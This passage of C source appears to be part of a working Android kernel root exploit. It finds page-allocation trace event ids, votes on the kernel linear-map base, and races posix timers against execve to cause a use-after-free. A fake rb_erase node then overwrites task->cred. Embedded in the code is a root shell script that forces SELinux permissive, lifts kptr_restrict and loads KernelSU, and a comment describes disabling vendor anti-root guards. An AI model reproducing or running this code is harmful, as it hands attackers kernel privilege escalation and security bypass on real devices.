        prev_buf[0] = '\0';
        if (pfd >= 0)
        {
            pn = read(pfd, prev_buf, sizeof(prev_buf) - 1);
            close(pfd);
        }
        if (pn > 0)
        {
            prev_buf[pn] = '\0';
            if (!strchr(prev_buf, '\n'))
                strncat(prev_buf, "\n", sizeof(prev_buf) - strlen(prev_buf) - 1);
        }
        else
            prev_buf[0] = '\0';
    }
    wr(TR "/buffer_size_kb", "16384\n");
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        if (prev_buf[0])
            wr(TR "/buffer_size_kb", prev_buf);
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();
    if (prev_buf[0])
        wr(TR "/buffer_size_kb", prev_buf);

    n = read_cpu(g_cpu, raw, 32u << 20);
    logf("[ids] trace bytes=%ld\n", n);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    if (np < MIN_PAGE_PAIRS)
    {
        logf("[-] page event discovery unreliable: pairs=%d < %d; refusing UAF\n",
             np, MIN_PAGE_PAIRS);
        return -1;
    }

    {
        /* Vote the role of each type id over ALL paired pfns rather than
         * trusting whichever single pfn happened to get the most hits.
         *
         * The pairing rule is "first sighting is the alloc, second is the
         * free", which holds within one CPU's ring order -- but a page that
         * was allocated before the window and freed inside it contributes a
         * free record first for that pfn.  A few hundred such pfns are enough
         * to flip the single-best-pair answer, and a swapped pair silently
         * aims the UAF with alloc and free exchanged.  Aggregating the votes
         * keeps the majority correct. */
        unsigned long long first_vote[1025], second_vote[1025];
        unsigned alloc = 0, freed = 0;
        unsigned long long best_first = 0, best_second = 0;

        memset(first_vote, 0, sizeof(first_vote));
        memset(second_vote, 0, sizeof(second_vote));
        for (int k = 0; k < np; k++)
        {
            if (!pairs[k].alloc_type || !pairs[k].free_type ||
                pairs[k].alloc_type == pairs[k].free_type)
                continue;
            first_vote[pairs[k].alloc_type] += pairs[k].hits;
            second_vote[pairs[k].free_type] += pairs[k].hits;
        }
        for (int t = 1; t <= 1024; t++)
            if (first_vote[t] > best_first)
            {
                best_first = first_vote[t];
                alloc = (unsigned)t;
            }
        for (int t = 1; t <= 1024; t++)
            if ((unsigned)t != alloc && second_vote[t] > best_second)
            {
                best_second = second_vote[t];
                freed = (unsigned)t;
            }
        if (!alloc || !freed)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = alloc;
        g_t_page_free = freed;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 1 ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid(), c = 0;
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        (void)detect_timer_site(raw, (size_t)n, me);
        c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, NULL);

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != 1 ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0, abest = 0, abestc = 0;

        for (int k = 0; k < hc; k++)
        {
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
            /* The linear-map base on this device family is 2 MiB aligned
             * (memory bank start); an unaligned candidate is a mispaired
             * (slab, pfn) vote, not a real base.  Observed: two runs on
             * one boot voted 0xffffff7f80000000 (aligned, x484) and
             * 0xffffff7ddcce4000 (unaligned, x62) -- the second would have
             * aimed every later physmap write at garbage.  Prefer an
             * aligned candidate whenever one clears the same vote floor,
             * and say so in the log. */
            if (!(hist[k] & 0x1fffffULL) && hcnt[k] > abestc)
            {
                abestc = hcnt[k];
                abest = hist[k];
            }
        }
        if (abestc >= 4 && abest != best)
        {
            logf("[base] dropping unaligned best=%#llx (%llu votes) for "
                 "aligned %#llx (%llu votes)\n", best, bestc, abest, abestc);
            best = abest;
            bestc = abestc;
        }
        logf("[base] made=%d c=%d rn=%d best=%#llx count=%llu\n", made,
             c, rn, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;

    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go))
        sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;

    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    for (int i = 0; i < 50000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

/* Stage timing: every run logs "[t] <stage> <ms>" so slow steps are visible
 * in the same log the user already sends.  g_t0 is set in main(). */
static void tmark(const char *stage)
{
    logf("[t] %-12s %ld ms\n", stage, now_ms() - g_t0);
}

static void park_exit(int code, const char *why)
{
    /* Two different situations, deliberately handled differently.
     *
     *  - Nothing held (g_held == 0): the run failed before anything leaked a
     *    stale timer node.  Nothing is owed to the kernel, so exit and let the
     *    caller retry.
     *  - A plant held (g_held > 0): the UAF won but the spray never reclaimed
     *    the page, so an unreaped zombie owns a stale node.  The parent must
     *    stay alive here.  Exiting reparents the zombie to init, which reaps
     *    it and runs the cleanup path this kernel can turn into a panic --
     *    exactly the reason the original code paused instead of returning.
     *
     * T28_NO_HOLD=1 restores the old "just exit" behaviour for automation
     * that would rather gamble than sit on a zombie. */
    /* _exit() skips the atexit handler that restores the trace ring size,
     * so every failed attempt was leaving 16 MB/CPU pinned (observed as
     * run 2 of the 2026-12-11 pair reporting orig=16387).  Tracing config
     * only -- restoring it is safe even while parked on a held zombie. */
    ring_restore();
    if (g_held && !getenv("T28_NO_HOLD"))
    {
        logf("[!] %s -- holding zombie; reboot before rerun "
             "(T28_NO_HOLD=1 to exit anyway)\n", why);
        fflush(stdout);
        for (;;)
            pause();
    }
    logf("[!] %s -- exiting (failed attempt; %s)\n", why,
         g_held ? "reboot before rerun" : "safe to retry");
    fflush(stdout);
    _exit(code);
}

/* Historical wrapper: every pre-endgame failure path exits with code 1
 * (the App treats that as a plain chain failure). */
static void park_forever(const char *why)
{
    park_exit(1, why);
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/* Reads back /sys/fs/selinux/enforce (1 = Enforcing, 0 = Permissive) so the
 * log records whether the byte-level write above actually landed.  A wrong
 * offset here is otherwise indistinguishable from a missed plant. */
static const char *getenforce_now(void)
{
    static char buf[8];
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);

    buf[0] = '?';
    buf[1] = '\0';
    if (fd < 0)
        return buf;
    if (read(fd, buf, 1) != 1)
        buf[0] = '?';
    buf[1] = '\0';
    close(fd);
    return buf[0] == '0' ? "Permissive" : buf[0] == '1' ? "Enforcing" : "?";
}

/* Real uid of a live (blocked) child, read back from /proc.  The burst-hit
 * oracle only proves that our spray reclaimed the freed order-1 page; it does
 * not prove that the rb_erase which carries the write happened afterwards.
 * When the killer loses the race the exec thread erases the node normally,
 * the reap still finds a clean tree, and the plant reports ok without a byte
 * written -- so the shell path verifies the effect and re-fires. */
static int proc_real_uid(pid_t pid, unsigned long *uid_out)
{
    char path[64], buf[1024];
    char *p;
    ssize_t n;
    int fd;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    p = strstr(buf, "\nUid:");
    if (!p)
        return -1;
    p += 5;
    while (*p == '\t' || *p == ' ')
        p++;
    *uid_out = strtoul(p, NULL, 10);
    return 0;
}

/* Wake the blocked child and read its own getuid/geteuid.  Valid only in
 * fake/diag/fullshell modes, where wait_child_main runs the peek protocol;
 * this is the only way to see task->cred (the fake cred), because /proc
 * reports real_cred. */
static int poke_child(int go_fd, int st_fd, char cmd, int *uid, int *euid)
{
    int st[2];

    if (write(go_fd, &cmd, 1) != 1)
        return -1;
    if (read(st_fd, st, sizeof(st)) != sizeof(st))
        return -1;
    if (uid)
        *uid = st[0];
    if (euid)
        *euid = st[1];
    return 0;
}

static int write_ksu_script(void)
{
    static const char script[] =
        "#!/system/bin/sh\n"
        "exec 2>&1\n"
        "echo '[ksu] flow=ghostlock-init'\n"
        "print_state() {\n"
        "  echo \"[ksu] $1 uid=$(id -u) seccomp=$(awk '/^Seccomp:/{print $2}' /proc/self/status) selinux=$(getenforce)\"\n"
        "}\n"
        "print_state before-ksud\n"
        "grep -E '^Cap' /proc/self/status\n"
        "PKG=${IC_KSU_PKG:-me.weishu.kernelsu}\n"
        "APK=$(pm path \"$PKG\" 2>/dev/null | head -1 | cut -d: -f2)\n"
        "KSUD=''\n"
        "if [ -n \"$APK\" ]; then "
        "KSUD=\"$(dirname \"$APK\")/lib/arm64/libksud.so\"; fi\n"
        "[ -x \"$KSUD\" ] || KSUD=$(find /data/app -path \"*/$PKG*/"
        "lib/arm64/libksud.so\" 2>/dev/null | head -1)\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/adb/ksu/bin/ksud\n"
        "if [ ! -f \"$KSUD\" ] && [ ! -x \"$KSUD\" ]; then echo '[ksu] ksud missing'; exit 1; fi\n"
        "# Copy ksud to /data/local/tmp so it is always executable\n"
        "# (/data/app may be mounted noexec on some devices).\n"
        "KSUD_TMP=/data/local/tmp/ksud_run\n"
        "cp -f \"$KSUD\" \"$KSUD_TMP\" 2>/dev/null\n"
        "chmod 755 \"$KSUD_TMP\" 2>/dev/null\n"
        "if [ -x \"$KSUD_TMP\" ]; then KSUD=\"$KSUD_TMP\"; fi\n"
        "echo \"[ksu] ksud=$KSUD version=$($KSUD --version 2>&1 | head -1)\"\n"
        "# KernelSU may already be resident from an earlier chain in this boot.\n"
        "# late-load would then fail on the duplicate module, and that failure\n"
        "# says nothing about this exploit -- skip straight to the state print.\n"
        "if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then\n"
        "  echo '[ksu] kernelsu already resident; skipping late-load'\n"
        "  KSU_RC=0\n"
        "else\n"
        "# Derive the KMI from the running kernel instead of hardcoding it:\n"
        "#   uname -r -> <major>.<minor>.<rest>-android<N>-...  =>  android<N>-<major>.<minor>\n"
        "# late-load's --kmi names the module ABI, and a wrong one loads a ko\n"
        "# that refuses to resolve symbols against this image.\n"
        "KMI=\"$(uname -r | grep -o 'android[0-9]*' | head -1)-$(uname -r | cut -d. -f1-2)\"\n"
        "# Pre-clean bin assets while SELinux is still Permissive.\n"
        "# The daemon will re-extract them; leftover files with wrong\n"
        "# labels cause EACCES after Enforcing is restored.\n"
        "rm -f /data/adb/ksu/bin/busybox /data/adb/ksu/bin/bootctl 2>/dev/null\n"
        "rm -f /data/adb/ksu/bin/resetprop 2>/dev/null\n"
        "mkdir -p /data/adb/ksu/bin\n"
        "echo \"[ksu] late-load kmi=$KMI\"\n"
        "\"$KSUD\" late-load --kmi \"$KMI\" --allow-shell "
        "--package-name \"$PKG\"\n"
        "KSU_RC=$?\n"
        "fi\n"
        "echo \"[ksu] late-load rc=$KSU_RC\"\n"
        "print_state after-ksud\n"
        "i=0\n"
        "while [ $i -lt 50 ]; do\n"
        "  grep -q '^kernelsu ' /proc/modules && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if grep -q '^kernelsu ' /proc/modules; then echo KSU_LOADED; "
        "else echo KSU_MISSING; fi\n"
        "print_state after-module\n"
        "echo '[ksu] ---- debug info begin ----'\n"
        "\"$KSUD\" debug info 2>&1\n"
        "echo \"[ksu] debug info rc=$?\"\n"
        "echo 0 > /proc/sys/kernel/dmesg_restrict 2>/dev/null\n"
        "echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null\n"
        "echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "KSU_INIT_RC=0\n"
        "INIT_LOG=/data/local/tmp/ksud-init.log\n"
        "# ksud late-load daemonises; its background process may have\n"
        "# already called setenforce(true) from init.c.  Force permissive\n"
        "# before any -x test so /data/adb/ksud is accessible.\n"
        "echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "# Wait up to 3s for the daemon to finish install() -> /data/adb/ksud.\n"
        "i=0; while [ $i -lt 30 ] && [ ! -f /data/adb/ksud ]; do "
        "i=$((i+1)); sleep 0.1; done\n"
        "chmod 755 /data/adb/ksud 2>/dev/null\n"
        "if [ -x /data/adb/ksud ]; then\n"
        "  KSUD=/data/adb/ksud\n"
        "elif [ -x \"$KSUD_TMP\" ]; then\n"
        "  KSUD=\"$KSUD_TMP\"\n"
        "fi\n"
        "echo \"[ksu] init ksud resolved to $KSUD\"\n"
        "echo '[ksu] init setup begin'\n"
        "# Fail closed if the stage log cannot be created.  Every result below is\n"
        "# written into this file, and the redirection on the block is silent, so\n"
        "# an unusable INIT_LOG would otherwise look like a clean empty run.\n"
        "if ! ( : >\"$INIT_LOG\" ) 2>/dev/null; then\n"
        "  echo '[ksu] cannot create init log; stage fails closed'\n"
        "  KSU_INIT_RC=1\n"
        "fi\n"
        "{\n"
        "  echo __INIT_BEGIN__\n"
        "  mkdir -p /data/adb/ksu/bin\n"
        "  # Wait for ksud daemon to finish (restorecon, ensure_binaries, etc.)\n"
        "  # so the init stages see correctly-labelled files and skip re-extraction.\n"
        "  i=0; while [ $i -lt 300 ] && pgrep -f ksud_run >/dev/null 2>&1; do "
        "i=$((i+1)); sleep 0.1; done\n"
        "  echo \"[ksu] daemon wait: ${i}x0.1s\"\n"
        "  echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "  echo \"[ksu] init ksud=$KSUD\"\n"
        "  # In late-load mode the kernel skips post-fs-data / boot-completed\n"
        "  # events (dispatch.c: ksu_late_loaded), and the daemon already ran\n"
        "  # ensure_binaries, restorecon, sepolicy, and module scripts.\n"
        "  # Just verify the daemon left a working ksud and the module is live.\n"
        "  if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then\n"
        "    echo '[ksu] late-load daemon completed; skipping redundant init stages'\n"
        "  else\n"
        "    echo \"[ksu] ksud not executable or module not loaded; ksud=$KSUD\"\n"
        "    KSU_INIT_RC=1\n"
        "  fi\n"
        "  if [ $KSU_INIT_RC -eq 0 ]; then\n"
        "    echo '[ksu] init stages complete'\n"
        "    echo __INIT_DONE__\n"
        "  else\n"
        "    echo __INIT_FAILED__\n"
        "  fi\n"
        "} >>\"$INIT_LOG\" 2>&1\n"
        "# The parent watches this file to decide whether the handoff is\n"
        "# complete.  __INIT_DONE__ is only written when every stage returned 0.\n"
        "# 644, not 666: the root worker's umask may leave it 0600, and the\n"
        "# parent (uid 2000) has to read it -- but there is no reason to make a\n"
        "# root-written log world-writable.\n"
        "chmod 644 \"$INIT_LOG\" 2>/dev/null\n"
        "cat \"$INIT_LOG\" 2>&1\n"
        "# ---- NO manager launch here -----------------------------------------\n"
        "# Do not `am start` the manager from this script.  This runs before the\n"
        "# parent has confirmed that the driver is up and configured; a manager\n"
        "# started now caches a dead driver fd (libksud opens it once and keeps\n"
        "# it), which is exactly the 'manager opens, shows jailbreak mode, then\n"
        "# closes itself' symptom.  The parent owns the manager lifecycle: it\n"
        "# waits for `kernelsu` to become resident and only then does one\n"
        "# force-stop + start.  Leave the app alone here.\n"
        "KSU_FINAL_ENFORCE=$(getenforce)\n"
        "echo \"[ksu] enforce=$KSU_FINAL_ENFORCE after init stages\"\n"
        "# Success is the module being resident and the init stages returning 0.\n"
        "# SELinux state is NOT part of it: ksud restores Enforcing on its own\n"
        "# once the driver is up (and that is the healthy end state -- the\n"
        "# framework only works with policy enforced).  Requiring Permissive\n"
        "# here flagged a perfectly good handoff as incomplete.\n"
        "if [ $KSU_INIT_RC -eq 0 ]; then\n"
        "  echo '[ksu] stage complete'\n"
        "else\n"
        "  echo '[ksu] stage incomplete: init stage failed'\n"
        "fi\n";
    static const char diag_script[] =
        "#!/system/bin/sh\n"
        "exec 2>&1\n"
        "echo \"[diag] uid=$(id -u) selinux=$(getenforce)\"\n"
        "echo \"[diag] ctx=$(cat /proc/self/attr/current 2>&1)\"\n"
        "grep -E '^(Cap|Seccomp)' /proc/self/status\n"
        "echo '--- around selinux_state ---'\n"
        "grep -B6 -A6 ' selinux_state$' /proc/kallsyms\n"
        "echo '--- lsm blob sizes ---'\n"
        "grep -E ' (landlock_blob_sizes|selinux_blob_sizes|safesetid_blob_sizes|bpf_lsm_blob_sizes)$' /proc/kallsyms\n"
        "echo '[diag] done'\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
    {
        logf("[-] create ksu_stage.sh failed errno=%d\n", errno);
        return -1;
    }
    const char *body = g_diag ? diag_script : script;
    size_t total = g_diag ? sizeof(diag_script) - 1 : sizeof(script) - 1;
    size_t done = 0;

    while (done < total)
    {
        ssize_t n = write(fd, body + done, total - done);
        if (n < 0 && errno == EINTR)
            continue;
        if (n <= 0)
            break;
        done += (size_t)n;
    }
    int sync_rc = fsync(fd);
    int sync_errno = sync_rc ? errno : 0;
    int close_rc = close(fd);
    int chmod_rc = chmod("/data/local/tmp/ksu_stage.sh", 0755);
    int chmod_errno = chmod_rc ? errno : 0;

    logf("[ksu] stage script bytes=%zu/%zu fsync=%d close=%d chmod=%d\n",
         done, total, sync_rc, close_rc, chmod_rc);

    /* A truncated or non-executable script must not be handed to the root
     * child: it would run a prefix of the handoff and report a confusing
     * stage failure much later, after the driver is already loaded. */
    if (done != total || sync_rc != 0 || chmod_rc != 0)
    {
        logf("[-] stage script unusable (done=%zu/%zu fsync_errno=%d "
             "chmod_errno=%d)\n",
             done, total, sync_errno, chmod_errno);
        return -1;
    }
    return 0;
}

__attribute__((unused)) static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write_retry(unsigned long long target, int mode,
                              const char *what, unsigned char *raw,
                              int max_attempts, struct plant_res *out)
{
    struct plant_res r;
    int retryable = 1;

    for (int attempt = 1; attempt <= max_attempts; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s attempt=%d/%d\n", what, attempt, max_attempts);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
            retryable = 0;
        logf("[-] stage %s miss; retrying\n", what);
    }
    /* 0=success, 1=all misses were exec-succeeded retryable cases,
     * -1=a target/zombie is held or an invariant failed. */
    return retryable ? 1 : -1;
}

__attribute__((unused)) static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

/*
 * Anti-root guard neutralisation.
 * Clears __tracepoint_sys_exit.funcs so no sys_exit callback can kill the
 * root child or later KernelSU helpers.
 *
 * The original code also cleared two task fields.  The PoC guessed that vivo
 * tags a task at `task+0x28` ("VR_TAG_B") and zeroed that word plus the whole
 * `thread_info.flags` word.  Neither write is supported by anything in the
 * image, and both are destructive:
 *
 *   - On a 6.6.89 build `task+0x28` is `thread_info.cpu` (BTF: flags@0x00,
 *     ttbr0@0x08, union@0x10, scs_base@0x18, scs_sp@0x20, cpu@0x28), so a zero
 *     write there corrupts the recorded CPU of a live task.  6.1 may differ,
 *     but nothing establishes that vivo tagged that word on 6.1 either.
